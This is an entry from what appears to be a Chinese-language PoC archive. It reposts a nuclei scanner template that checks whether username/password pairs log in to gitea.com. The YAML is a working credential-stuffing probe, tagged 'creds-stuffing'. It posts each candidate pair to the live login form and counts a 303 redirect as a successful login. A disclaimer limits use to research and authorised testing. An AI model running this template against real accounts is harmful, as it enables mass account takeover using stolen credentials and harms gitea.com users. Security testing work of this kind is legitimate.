---
title: 'gitea-login-check: gitea.com Login Check'
cve: ''
severity: 高危
type: ''
vendor: gitea
product: gitea
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/gitea-login-check.yaml
biupoc_url: https://poc.biu.life/ti/D8TUGrw6uY43I4oAVCf8TzgqaioEjj7jxyD7cyKlRPRq_pDPwcoClTizhLNqHcTfk3Y4ENifCqsI
references:
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://www.scribd.com/document/750003702/nykaa
- https://gitea.com/user/login
- https://docs.gitea.com/usage/authentication
- https://cloud.gitea.com/
- https://about.gitea.com/
- https://corp.gitea.com/
- https://forum.gitea.com/t/how-to-use-docker-login-action/7171
- https://gitea.com/gitea/tea/src/tag/v0.4.1/cmd/login.go
---

# gitea-login-check: gitea.com Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D8TUGrw6uY43I4oAVCf8TzgqaioEjj7jxyD7cyKlRPRq_pDPwcoClTizhLNqHcTfk3Y4ENifCqsI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：gitea
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid gitea account.

## PoC

```yaml
id: gitea-login-check

info:
  name: gitea.com Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid gitea account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 1
  tags: cloud,creds-stuffing,login-check,gitea,vuln

self-contained: true

http:
  - raw:
      - |
        POST https://gitea.com/user/login HTTP/1.1
        Host: gitea.com
        Content-Type: application/x-www-form-urlencoded

        user_name={{username}}&password={{password}}

    extractors:
      - type: dsl
        dsl:
          - username
          - password

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Location: /'

      - type: status
        status:
          - 303
# digest: 4a0a00473045022100a81bf6c726ec7924b245a9163fc205edf54d09ff7f6f0ab7fd5c8a1a238968470220220cd6cd6aef5b9499ff83b74a039b2f8b7d6f3bd057465c7f010759cd3b5e26:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gitea-login-check-gitea-com-login-check.yaml`](../../pocs/2025/2025_gitea-login-check-gitea-com-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/gitea-login-check.yaml
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://www.scribd.com/document/750003702/nykaa
- https://gitea.com/user/login
- https://docs.gitea.com/usage/authentication
- https://cloud.gitea.com/
- https://about.gitea.com/
- https://corp.gitea.com/
- https://forum.gitea.com/t/how-to-use-docker-login-action/7171
- https://gitea.com/gitea/tea/src/tag/v0.4.1/cmd/login.go
